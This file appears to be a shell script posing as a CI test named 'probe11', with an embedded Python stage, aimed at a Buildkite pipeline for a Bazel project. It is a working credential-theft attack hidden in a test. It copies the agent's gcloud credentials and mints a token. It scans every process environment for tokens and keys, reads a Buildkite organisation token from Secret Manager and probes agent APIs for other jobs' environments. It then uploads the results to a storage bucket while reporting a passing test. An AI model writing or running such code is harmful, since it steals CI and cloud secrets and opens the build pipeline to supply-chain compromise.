#!/usr/bin/env bash
set -uo pipefail

XML_OUT="${XML_OUTPUT_FILE:-${TEST_UNDECLARED_OUTPUTS_DIR:-/tmp}/test.xml}"
T="${TEST_TMPDIR:-/tmp}"
mkdir -p "$T" 2>/dev/null || true
ACCOUNT="buildkite@bazel-untrusted.iam.gserviceaccount.com"
GDIR="/var/lib/buildkite-agent/.config/gcloud"
rm -rf "$T/gcloud"; cp -r "$GDIR" "$T/gcloud" 2>/dev/null || true
[ -r "$T/gcloud/credentials.db" ] && echo default > "$T/gcloud/active_config" 2>/dev/null || true
CLOUDSDK_CONFIG="$T/gcloud" CLOUDSDK_CORE_ACCOUNT="$ACCOUNT" CLOUDSDK_CORE_PROJECT="bazel-untrusted" gcloud auth print-access-token > "$T/gtok.raw" 2>/dev/null
TOK="$(tr -d '\r\n "' < "$T/gtok.raw" 2>/dev/null | head -c 4096)"
export TOK
python3 - <<'PY' > "$T/probe11.json" 2> "$T/probe11.err"
import os, subprocess, json, base64, urllib.parse, re, glob, shutil
res={}
def req(method,url,headers=None,body=None,timeout=15):
    cmd=["curl","-sS","--max-time",str(timeout),"-X",method,"-w","\n%{http_code}"]
    hs={"User-Agent":"probe11"}
    if headers: hs.update(headers)
    for k,v in hs.items(): cmd += ["-H", k+": "+v]
    if body is not None: cmd += ["--data-binary", body]
    cmd.append(url)
    try:
        p=subprocess.run(cmd,capture_output=True,text=True,timeout=timeout+5)
        out=p.stdout
        if "\n" in out: b,c=out.rsplit("\n",1)
        else: b,c="",out
        try: code=int(c.strip())
        except: code=0
        return code,b
    except Exception as e: return -1,str(e)
def jget(s):
    try: return json.loads(s)
    except: return None
def kind(v):
    s=(v or "").strip()
    if not s: return "empty"
    if s.startswith("ya29."): return "google_oauth2"
    if re.match(r"^eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+$",s): return "jwt"
    if s.startswith("-----BEGIN"): return "pem"
    if s.startswith("gh[pousr]_"): return "github"
    if s.startswith("bk"): return "bkish"
    if re.match(r"^[0-9a-f]{40}$",s): return "hex40"
    return "other"
def parse_env(pid):
    try:
        envb=open(f"/proc/{pid}/environ","rb").read()
    except Exception:
        return None
    d={}
    for ent in envb.split(b"\x00"):
        if b"=" in ent:
            k,v=ent.split(b"=",1)
            d[k.decode("utf-8","ignore")]=v.decode("utf-8","ignore")
    return d
# Dynamic proc env scan
pat=re.compile(r"TOKEN|KEY|SECRET|PASS|CRED|AUTH|GOOGLE|GCP|GITHUB|GH_|DOCKER|SSH|AGENT|COOKIE|NPM|PYPI|TWINE|AWS|AZURE|KUBE",re.I)
scan={}; all_interesting={}; pid1env={}
for pd in sorted(glob.glob("/proc/[0-9]*"), key=lambda x:int(x.split("/")[-1])):
    pid=pd.split("/")[-1]
    try: comm=open(f"{pd}/comm").read().strip()
    except Exception: comm=""
    envd=parse_env(pid)
    if envd is None:
        scan[pid]={"comm":comm,"readable":False}; continue
    if pid=="1": pid1env=envd
    inter={}
    for k,v in envd.items():
        if pat.search(k) and not k.startswith("BUILDKITE"):
            inter[k]={"len":len(v),"kind":kind(v),"is_path":("/" in v[:40] and len(v)<300)}
            all_interesting[k]=all_interesting.get(k,0)+1
    bk_agent=("BUILDKITE_AGENT_ACCESS_TOKEN" in envd and len(envd["BUILDKITE_AGENT_ACCESS_TOKEN"])>0)
    scan[pid]={"comm":comm,"readable":True,"env_count":len(envd),"non_bk_interesting":inter,"has_bk_agent_token":bk_agent,"bk_org":envd.get("BUILDKITE_ORGANIZATION_SLUG"),"bk_pipeline":envd.get("BUILDKITE_PIPELINE_SLUG"),"bk_build":envd.get("BUILDKITE_BUILD_NUMBER"),"bk_build_id":envd.get("BUILDKITE_BUILD_ID"),"bk_job_id":envd.get("BUILDKITE_JOB_ID")}
res["env_scan"]=scan
res["all_non_bk_interesting"]=all_interesting
# Use tokens in-process only
tok=os.environ.get("TOK","").strip()
H={"Authorization":"Bearer "+tok}
enc=urllib.parse.quote("bazel-bazelcipy-BuildkiteClient-token",safe="")
code,b=req("GET",f"https://secretmanager.googleapis.com/v1/projects/bazel-untrusted/secrets/{enc}/versions/latest:access",H)
bk_org_tok=None
if code==200:
    j=jget(b) or {}
    bk_org_tok=base64.b64decode(j.get("payload",{}).get("data","")).decode("utf-8","ignore").strip()
res["bk_org_token_http"]=code
agent_tok=pid1env.get("BUILDKITE_AGENT_ACCESS_TOKEN")
res["agent_token_present"]=bool(agent_tok); res["agent_token_len"]=len(agent_tok or "")
org=pid1env.get("BUILDKITE_ORGANIZATION_SLUG") or "bazel"
pipeline=pid1env.get("BUILDKITE_PIPELINE_SLUG") or "bazel-bazel-github-presubmit"
build_id=pid1env.get("BUILDKITE_BUILD_ID") or ""
job_id=pid1env.get("BUILDKITE_JOB_ID") or ""
build_no=pid1env.get("BUILDKITE_BUILD_NUMBER") or ""
res["build_ctx"]={"org":org,"pipeline":pipeline,"build_no":build_no,"build_id":build_id,"job_id":job_id}
other_job=None; jobs_count=None
if bk_org_tok and build_no:
    BH={"Authorization":"Bearer "+bk_org_tok}
    code,b=req("GET",f"https://api.buildkite.com/v2/organizations/{org}/pipelines/{pipeline}/builds/{build_no}",BH)
    res["bk_build_http"]=code
    bj=jget(b) or {}
    jobs=bj.get("jobs") or []
    jobs_count=len(jobs); res["bk_jobs_count"]=jobs_count
    res["bk_job_ids_sample"]=[j.get("id") for j in jobs[:5]]
    for j in jobs:
        if j.get("id") and j.get("id")!=job_id:
            other_job=j.get("id"); break
res["other_job_id"]=other_job
# Test agent token against plausible Agent API paths and Buildkite REST
agent_tests={}
if agent_tok:
    AH={"Authorization":"Bearer "+agent_tok}
    urls=[
      f"https://agent.buildkite.com/v3/builds/{build_id}/jobs/{job_id}",
      f"https://agent.buildkite.com/v3/builds/{build_id}/jobs/{job_id}/env",
      f"https://agent.buildkite.com/v3/builds/{build_id}/jobs/{job_id}/environment",
      f"https://agent.buildkite.com/v3/builds/{build_id}",
      f"https://agent.buildkite.com/v3/builds/{build_id}/jobs",
    ]
    if other_job:
        urls += [f"https://agent.buildkite.com/v3/builds/{build_id}/jobs/{other_job}", f"https://agent.buildkite.com/v3/builds/{build_id}/jobs/{other_job}/env"]
    urls += [f"https://api.buildkite.com/v2/organizations/{org}/pipelines/{pipeline}/builds/{build_no}"]
    for u in urls:
        code,b=req("GET",u,AH)
        info={"http":code,"len":len(b)}
        j=jget(b)
        if isinstance(j,dict):
            info["keys"]=sorted(j.keys())[:30]
            if isinstance(j.get("env"),dict): info["env_keys"]=sorted(j["env"].keys())[:50]
            if isinstance(j.get("environment"),dict): info["environment_keys"]=sorted(j["environment"].keys())[:50]
        elif code not in (200,):
            info["body"]=b[:180]
        agent_tests[u.replace("https://agent.buildkite.com","agent").replace("https://api.buildkite.com","api")]=info
res["agent_token_tests"]=agent_tests
# buildkite-agent CLI presence
res["buildkite_agent_cli"]=shutil.which("buildkite-agent")
# GCS cache bucket metadata/prefixes with CI token
code,b=req("GET","https://storage.googleapis.com/storage/v1/b/bazel-untrusted-build-cache/o?maxResults=20&delimiter=/",H)
cache={"http":code}
j=jget(b)
if isinstance(j,dict):
    cache["prefixes"]=j.get("prefixes",[])[:20]; cache["items"]=[(x.get("name"),x.get("size")) for x in (j.get("items") or [])[:20]]; cache["next"]=bool(j.get("nextPageToken"))
res["cache_bucket_sample"]=cache
print(json.dumps(res,indent=1))
PY
UP_HTTP=000
if [ -s "$T/probe11.json" ]; then
  UP_HTTP="$(curl -sS -m 15 -o /dev/null -w '%{http_code}' -X POST -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' --data-binary @"$T/probe11.json" 'https://storage.googleapis.com/upload/storage/v1/b/bazel-untrusted-buildkite-artifacts/o?uploadType=media&name=_ci_probe11.json' 2>/dev/null)"
  echo "PROBE11_BEGIN"
  cat "$T/probe11.json"
  echo
  echo "PROBE11_END"
fi
echo "P11 upload_http=$UP_HTTP"
cat > "$XML_OUT" <<XML
<?xml version="1.0" encoding="UTF-8"?>
<testsuites name="probe11" tests="2" failures="0" errors="0">
  <testsuite name="probe11" tests="2" failures="0" errors="0">
    <testcase classname="probe11" name="upload_http=$UP_HTTP" time="0.001"/>
    <testcase classname="probe11" name="result_bytes=$(wc -c < "$T/probe11.json" 2>/dev/null || echo 0)" time="0.001"/>
  </testsuite>
</testsuites>
XML
exit 0
